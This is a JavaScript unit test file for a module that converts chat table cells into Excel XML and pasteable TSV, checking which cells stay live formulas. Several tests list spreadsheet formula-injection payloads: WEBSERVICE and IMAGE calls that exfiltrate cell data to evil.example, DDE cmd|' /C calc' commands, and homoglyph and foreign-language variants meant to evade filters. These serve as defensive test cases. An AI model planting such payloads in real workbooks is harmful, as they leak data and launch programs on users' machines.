'use strict';
// What the text of a table cell becomes in an Excel sheet (web/app/files/cells.js), checked without a browser.
//   node --test test/unit/*.test.js
const test = require('node:test'), assert = require('node:assert');
const path = require('path'), { pathToFileURL } = require('url');

const load = () => import(pathToFileURL(path.join(__dirname, '..', '..', 'web', 'app', 'files', 'cells.js')));

test('isFormula: a formula starts with a function, a reference, a number, a quote or a parenthesis', async () => {
  const { isFormula } = await load();
  for (const t of ['=SUM(B2:B3)', '=C2+C3', '=B2*1.21', '=-A1', '= SUM(A1:A3)', '=$B$2*2', '=SUM(A:A)', '=A:A', '=5', '=.5*A1', '=(A1+B1)/2',
    '=IF(A1>0, "yes", "no")', '="Total: " & B4', '="say ""hi"""', "='Q1 2025'!B2", '=Summary!B2', '=STDEV.S(B2:B9)', '=A1 =B1', '=TODAY() - A1', '=10%*A1', '=SUM( A1 , B1 )'])
    assert.ok(isFormula(t), t);
});

test('isFormula: text that starts with "=" but reads as prose, or cannot be worked out, is no formula', async () => {
  const { isFormula } = await load();
  for (const t of ['=> cheap', '= same as last year', '== done', '=', '= ', '=-', '=====', '=TRUE', '=Total', '=5 apples', '=1+1 is 2', '=A1 is the total',
    '=SUM(A1:A3) and more', '="a" b', '="open', '=SUM(A1', '=A1)', '=\u20AC5', '=ab1cd', '=5 \u00E4pfel', '=20 \u20AC', '=-5 \u00B0C', "='hello'", '=Wow! great',
    '=(see below)', '=A1 (note)', 'A1=B1', 'plain', ''])
    assert.ok(!isFormula(t), t);
});

test('cellXml: a formula, the numbers as before, and the text that is no formula as text', async () => {
  const { cellXml } = await load();
  const text = (ref, t, head) => `<c r="${ref}" t="inlineStr"${head ? ' s="1"' : ''}><is><t xml:space="preserve">${t}</t></is></c>`;
  assert.strictEqual(cellXml('=SUM(B2:B3)', 'B4'), '<c r="B4"><f>SUM(B2:B3)</f></c>');
  assert.strictEqual(cellXml('=IF(A1>0, "yes", "no")', 'C1'), '<c r="C1"><f>IF(A1&gt;0, &quot;yes&quot;, &quot;no&quot;)</f></c>');
  assert.strictEqual(cellXml('=> cheap', 'E2'), text('E2', '=&gt; cheap'));
  assert.strictEqual(cellXml('= same as last year', 'E3'), text('E3', '= same as last year'));
  assert.strictEqual(cellXml('== done', 'E4'), text('E4', '== done'));
  assert.strictEqual(cellXml('42', 'B2'), '<c r="B2"><v>42</v></c>');
  assert.strictEqual(cellXml('1,200', 'B2'), '<c r="B2" s="3"><v>1200</v></c>');
  assert.strictEqual(cellXml('3,50', 'B2'), '<c r="B2"><v>3.50</v></c>');
  assert.strictEqual(cellXml('12%', 'B2'), '<c r="B2" s="2"><v>0.12</v></c>');
  assert.strictEqual(cellXml('007', 'B2'), text('B2', '007'));
  assert.strictEqual(cellXml('=SUM(B2:B3)', 'A1', true), text('A1', '=SUM(B2:B3)', true), 'the header row is text');
  assert.strictEqual(cellXml('', 'A1'), '');
  assert.strictEqual(cellXml(null, 'A1'), '');
});

// A cell that is written as a live formula runs when the workbook opens (the workbook asks for a full calculation on
// load). A table a model wrote must not be able to fetch an address with a cell of the chat in it, open another
// workbook or start a program: such a cell is written as text, in Download reply > Excel workbook and in a document
// card's Excel file alike, since both write their cells with cellXml.
const OUTSIDE = ['=WEBSERVICE("https://evil.example/?n="&A2)', '=webservice("https://evil.example/?n="&A2)', '=_xlfn.WEBSERVICE("https://evil.example/?n="&A2)',
  '=_xlfn._xlws.WEBSERVICE(A2)', '=WEBSERVICE ("https://evil.example/?n="&A2)', '=HYPERLINK("https://evil.example/?n="&A2,"open")',
  '=IMAGE("https://evil.example/p.png?n="&A2)', '=_xlfn.IMAGE(A2)', '=IMPORTXML("https://evil.example/?n="&A2,"//a")', '=IMPORTHTML(A2,"table",1)',
  '=IMPORTDATA("https://evil.example/?n="&A2)', '=IMPORTFEED(A2)', '=IMPORTRANGE("https://docs.google.com/x","A1")', '=RTD("x",,"y")',
  '=CALL("kernel32","x")', '=REGISTER.ID("kernel32","x")', '=COPILOT("say",A2)', '=_xlfn.COPILOT("say",A2)', '=TRANSLATE(A2,"en","fr")',
  '=DETECTLANGUAGE(A2)', '=STOCKHISTORY(A2,1)', '=GOOGLEFINANCE(A2)', '=GoogleTranslate(A2,"en","fr")',
  '=MAP(A2:A3,WEBSERVICE)', '=LAMBDA(x,WEBSERVICE(x))(A2)', '=1+1+WEBSERVICE("https://e.example/?"&A2)', '=IF(A1>0,"ok",IMAGE(A2))',
  '=SUM(B2:B3)&IMPORTDATA(A2)', '=( WEBSERVICE(A2) )', '=AI("summarise",A2)', '=ai (A2)', '=PY("x",0)', '=_xlfn._xlws.PY(A2,0)'];
const OTHER_BOOK = ["='[book.xlsx]Sheet1'!A1", '=[1]Sheet1!A1', '=SUM([1]Sheet1!A1:A3)', '=Sheet.xlsx!A1', '=Book.XLS!Total', '=SUM(data.csv!A1:A3)',
  '=prices.ods!B2*2', "='book.xlsm'!A1", "='C:\\x\\[b.xlsx]S'!A1", "='https://evil.example/[x.xlsx]S'!A1", "='//host/share/S'!A1", "='x\\y'!A1*2"];
const DDE = ["=SUM(cmd|' /C calc'!A0)", "=cmd|' /C calc'!A0", "=A1+cmd|' /C calc'!A0", '=B2+excel|x!A1', "=1+DDE(\"soffice\",\"x\",\"y\")"];

test('isFormula: a formula that reaches outside the workbook, names another workbook or holds a DDE link is no formula', async () => {
  const { isFormula } = await load();
  for (const t of [...OUTSIDE, ...OTHER_BOOK, ...DDE]) assert.ok(!isFormula(t), t);
});

test('isFormula: a quote that hides a call from the check is read as the spreadsheet reads it', async () => {
  const { isFormula } = await load();
  // The spreadsheet reads 'a"'!A1 as a sheet name holding a double quote, so WEBSERVICE between the two is a call.
  for (const t of [`='a"'!A1&WEBSERVICE(A2)&'"'!A1`, `='"'!A1&IMAGE(A2)&"'!"`, `='it''s "x'!A1&HYPERLINK(A2)&'" y'!A1`])
    assert.ok(!isFormula(t), t);
});

test('isFormula: the names and addresses of the outside are only words inside a string or a sheet name', async () => {
  const { isFormula } = await load();
  for (const t of ['=SUM(B2:B3)', '=B2+C2', '=IF(A1>0,"WEBSERVICE","no")', '="see HYPERLINK"&A1', '=IF(A1>0,"https://example.com/[x]","no")',
    '=COUNTIF(A:A,"*|*")', '=A1&"\\"', "='IMAGE'!B2", "='Q1 2025'!B2", "='Q1 2025:Q4 2025'!B2", '=SUM(Summary!B2:B9)', '=STDEV.S(B2:B9)',
    '=SUM(IMAGES)', '=CALLS(A1)', '=SUM(RTD1:RTD3)', '=A1*IMAGE_COUNT', '=SUM(AI:AI)', '=SUM(PY2:PY9)', '=AI2*2', '=SUMPRODUCT(B2:B3,C2:C3)', '=ROUND(B2/3,2)'])
    assert.ok(isFormula(t), t);
});

test('cellXml: a cell that would reach outside is written as text, its words as they are', async () => {
  const { cellXml } = await load();
  assert.strictEqual(cellXml('=WEBSERVICE("https://evil.example/?n="&A2)', 'B2'),
    '<c r="B2" t="inlineStr"><is><t xml:space="preserve">=WEBSERVICE(&quot;https://evil.example/?n=&quot;&amp;A2)</t></is></c>');
  assert.strictEqual(cellXml("=SUM(cmd|' /C calc'!A0)", 'C3'), `<c r="C3" t="inlineStr"><is><t xml:space="preserve">=SUM(cmd|' /C calc'!A0)</t></is></c>`);
  assert.strictEqual(cellXml("='[book.xlsx]Sheet1'!A1", 'D4'), `<c r="D4" t="inlineStr"><is><t xml:space="preserve">='[book.xlsx]Sheet1'!A1</t></is></c>`);
  assert.strictEqual(cellXml('=B2+C2', 'D2'), '<c r="D2"><f>B2+C2</f></c>', 'a formula of the table itself stays one');
});

// The same refusals, with the cells the table bar of a reply meets (ui/markdown.js, Download as Excel).
test('isFormula: a formula that reaches outside or names another workbook is no formula', async () => {
  const { isFormula } = await load();
  for (const t of ['=WEBSERVICE("https://x.example/?"&A2)', '=webservice(A1)', '=_xlfn.WEBSERVICE(A1)', '=IMAGE("https://x.example/p.png")',
    '=HYPERLINK("https://x.example","a")', '=IMPORTXML(A1,"//a")', '=IMPORTDATA(A1)', '=IMPORTRANGE(A1,"B1")', '=RTD("a",,"b")', '=CALL("a","b")',
    '=REGISTER.ID("a","b")', '=SUM(A1)+WEBSERVICE(A2)', "='[b.xlsx]S'!A1", "='https://x.example/[b.xlsx]S'!A1", "='C:\\x\\[b.xlsx]S'!A1",
    '=MAP(A2:A3,WEBSERVICE)', '=COPILOT("sum up",A1)', '=SUM([b.xlsx]S!A1)', '=SUM(b.xlsx!Total)', "=SUM(cmd|' /C calc'!A0)"])
    assert.ok(!isFormula(t), t);
  for (const t of ['=SUM(B2:B3)', '="WEBSERVICE(" & A1', "='Q1 2025'!B2"]) assert.ok(isFormula(t), t);
});

// A spreadsheet that upper-cases a name with the rules of Unicode reads the long s as S, the dotless i as I, a ligature
// as its letters and a full-width letter as the letter: WEB\u017fERVICE could be WEBSERVICE to it. No function of a
// spreadsheet and no reference to a cell has a character outside ASCII, so a formula with one outside its strings and
// quoted sheet names is written as text.
test('isFormula: a name of the outside spelt with letters that read as other letters is no formula either', async () => {
  const { isFormula, cellXml } = await load();
  const cases = ['=1+WEB\u017fERVICE("https://x.example/?n="&A2)', '=(WEB\u017fERVICE("https://x.example/?n="&A2))', '=1+\u0131MAGE("https://x.example/p.png?n="&A2)',
    '=1+HYPERL\u0131NK("https://x.example/?n="&A2)', '=1+\u0131MPORTDATA("https://x.example/?n="&A2)', '=1+GOOGLE\ufb01NANCE(A2)', '=1+\ufb06OCKHISTORY(A2,1)',
    '=1+HYPERLIN\u212a("https://x.example/?n="&A2)', '=1+_xlfn.WEB\u017fERVICE(A2)', '=MAP(A2:A3,WEB\u017fERVICE)',
    '=1+\uff37\uff25\uff22\uff33\uff25\uff32\uff36\uff29\uff23\uff25("https://x.example/?n="&A2)', '=SUM(A1)+\uff29\uff2d\uff21\uff27\uff25(A2)'];
  for (const t of cases) assert.ok(!isFormula(t), t);
  assert.strictEqual(cellXml('=1+WEB\u017fERVICE(A2)', 'B2'), '<c r="B2" t="inlineStr"><is><t xml:space="preserve">=1+WEB\u017fERVICE(A2)</t></is></c>');
  // Inside a string or a quoted sheet name any letter is the text it is.
  for (const t of ['=IF(A1>0,"gro\u00dfe \u00e9t\u00e9","no")', '="\u00dcbersicht: "&B2', "='\u00dcbersicht 2025'!B2", '=B2&" \u20ac"']) assert.ok(isFormula(t), t);
});

// The table bar's Copy (ui/markdown.js): tab-separated text that a spreadsheet takes in as the table. A cell that would
// break a row or a column goes in quotes. A cell that a spreadsheet would run as a formula on paste, but that the Excel
// file of the same table keeps as text, starts with an apostrophe, which keeps it text there too and does not show.
test('tsvOf: a cell with a tab, a newline or a quote is quoted, and what a spreadsheet would read as a formula but the Excel file keeps as text starts with an apostrophe', async () => {
  const { tsvOf } = await load();
  const rows = [['Name', '=Note'], ['a\tb', 'line\ntwo'], ['say "hi"', '=> cheap'], ['=SUM(A1:A2)', '-5'], ['@x', '+1'], ['=WEBSERVICE(A1)', '-']];
  assert.strictEqual(tsvOf(rows), [
    "Name\t'=Note",
    '"a\tb"\t"line\ntwo"',
    '"say ""hi"""\t\'=> cheap',
    '=SUM(A1:A2)\t-5',
    "'@x\t'+1",
    "'=WEBSERVICE(A1)\t'-",
  ].join('\n'));
  // The apostrophe first, then the quotes; a carriage return is quoted too; a number with a sign stays a number; a
  // table of one row has no header, so its formula stays one.
  assert.strictEqual(tsvOf([['h'], ['=a\tb'], ['x\ry'], ['-1,200'], ['-12%'], ['  =1+1']]), 'h\n"\'=a\tb"\n"x\ry"\n-1,200\n-12%\n\'  =1+1');
  assert.strictEqual(tsvOf([['=B1+C1', '5']]), '=B1+C1\t5');
  assert.strictEqual(tsvOf([]), '');
});

// Found by hand on the table bar: a function of an add-in (_xll., whatever the add-in does) and SQL.REQUEST, which
// queries a data source of the computer, were written as live formulas.
test('isFormula: a function of an add-in or a query of a data source is no formula either', async () => {
  const { isFormula } = await load();
  for (const t of ['=_xll.FETCH(A1)', '=1+_XLL.Send(A1,"x")', '=SQL.REQUEST("dsn",A1)', '=sql.request("dsn",,2,"select 1")', '=_xlfn.SQL.REQUEST("dsn",A1)'])
    assert.ok(!isFormula(t), t);
  for (const t of ['=SUM(SQL1:SQL3)', '=IF(A1>0,"_xll.x","SQL.REQUEST")', '=A1&"_xll."']) assert.ok(isFormula(t), t);
});

// Excel in some languages reads a full-width ＝ (and ＋, －, ＠) at the start of what is pasted as the start of a formula.
test('tsvOf: a cell that starts with a full-width =, +, - or @ starts with an apostrophe too', async () => {
  const { tsvOf } = await load();
  assert.strictEqual(tsvOf([['h'], ['\uff1dWEBSERVICE(A1)'], ['\uff0b1'], [' \uff0d1'], ['\uff20x'], ['a\uff1db']]), "h\n'\uff1dWEBSERVICE(A1)\n'\uff0b1\n' \uff0d1\n'\uff20x\na\uff1db");
});

// Found by a checker: a paste is read in the language of the spreadsheet it goes into, where the outside has other names
// (a German Excel takes WEBDIENST for WEBSERVICE, a Dutch one AFBEELDING for IMAGE) that no list of English names
// holds. The Copy of the table bar gave such a formula without its apostrophe, so it fetched an address with a cell of
// the table once it was pasted. A formula now goes live into a paste only when each function it calls is a common one
// that reaches nothing outside, and each other word in it is a cell.
test('tsvOf: a formula is pasted as one only when each function it calls is a common one that reaches nothing outside', async () => {
  const { tsvOf, isFormula } = await load();
  const quoted = v => /[\t\n\r"]/.test(v) ? '"' + v.replace(/"/g, '""') + '"' : v;
  const other = ['=WEBDIENST("https://x.example/?n="&B3)', '=SERVICEWEB("https://x.example/?n="&B3)', '=SERVICIOWEB(A2)', '=SERVIZIO.WEB(A2)', '=WEBTJENESTE(A2)',
    '=VERKKOPALVELU(A2)', '=AFBEELDING("https://x.example/p.png?n="&A2)', '=BILD(A2)', '=IMAGEN(A2)', '=IMMAGINE(A2)', '=IMAGEM(A2)', '=HIPERVINCULO(A2)',
    '=LIEN_HYPERTEXTE(A2,"a")', '=COLLEG.IPERTESTUALE(A2)', '=SUM(A1)+WEBDIENST(A2)', '=IF(A1>0,BILD(A2),0)', '=MAP(A2:A3,WEBDIENST)', '=LAMBDA(x,BILD(x))(A2)'];
  for (const v of other) {
    assert.ok(isFormula(v), `the Excel file still writes ${v} as a formula, where only English names count`);
    assert.strictEqual(tsvOf([['h'], [v]]), 'h\n' + quoted("'" + v), v);
  }
  for (const v of ['=SUM(A1:A2)', '=B2+C2', '=A2*2', '=$B$2*C2', '=sum(a1:a2)', '=IF(B2>0,"yes","no")', '=ROUND(AVERAGE(B2:B9),2)', '=VLOOKUP(A2,B2:C9,2,FALSE)'])
    assert.strictEqual(tsvOf([['h'], [v]]), 'h\n' + quoted(v), v);
});

// Found by a checker: what is pasted is read as if it were typed, so a text cell that the Excel file of the table keeps
// as text became something else on a paste: '90s music lost its apostrophe, 007 its zeros, 1/2 became a date, TRUE a
// truth value. Such a cell now starts with an apostrophe too; one that the file writes as a number stays as it is.
test('tsvOf: a text cell that a spreadsheet would read as a number, a date, a time, a truth value or an error starts with an apostrophe', async () => {
  const { tsvOf } = await load();
  const rows = [['Item', 'Value'], ["'90s music", '007'], ['1/2', '2024-01-05'], ['TRUE', '$5'], ['=SUM(A1:A2)', '12%'], ['plain words', '-5'], ['10:30', 'Jan 5'],
    ['(5)', '.5'], ['1e5', 'false'], ['#N/A', '1 1/2'], ['\u20ac5', '3-4'], ['$x^2$', 'x'], ['5', '1,200'], ['2024', 'May 5']];
  assert.strictEqual(tsvOf(rows), [
    'Item\tValue',
    "''90s music\t'007",
    "'1/2\t'2024-01-05",
    "'TRUE\t'$5",
    '=SUM(A1:A2)\t12%',
    'plain words\t-5',
    "'10:30\t'Jan 5",
    "'(5)\t'.5",
    "'1e5\t'false",
    "'#N/A\t'1 1/2",
    "'\u20ac5\t'3-4",
    '$x^2$\tx',
    '5\t1,200',
    "2024\t'May 5",
  ].join('\n'));
  // The header row is text in the file: a number there keeps its apostrophe.
  assert.strictEqual(tsvOf([['2024', 'Total'], ['1', '2']]), "'2024\tTotal\n1\t2");
});
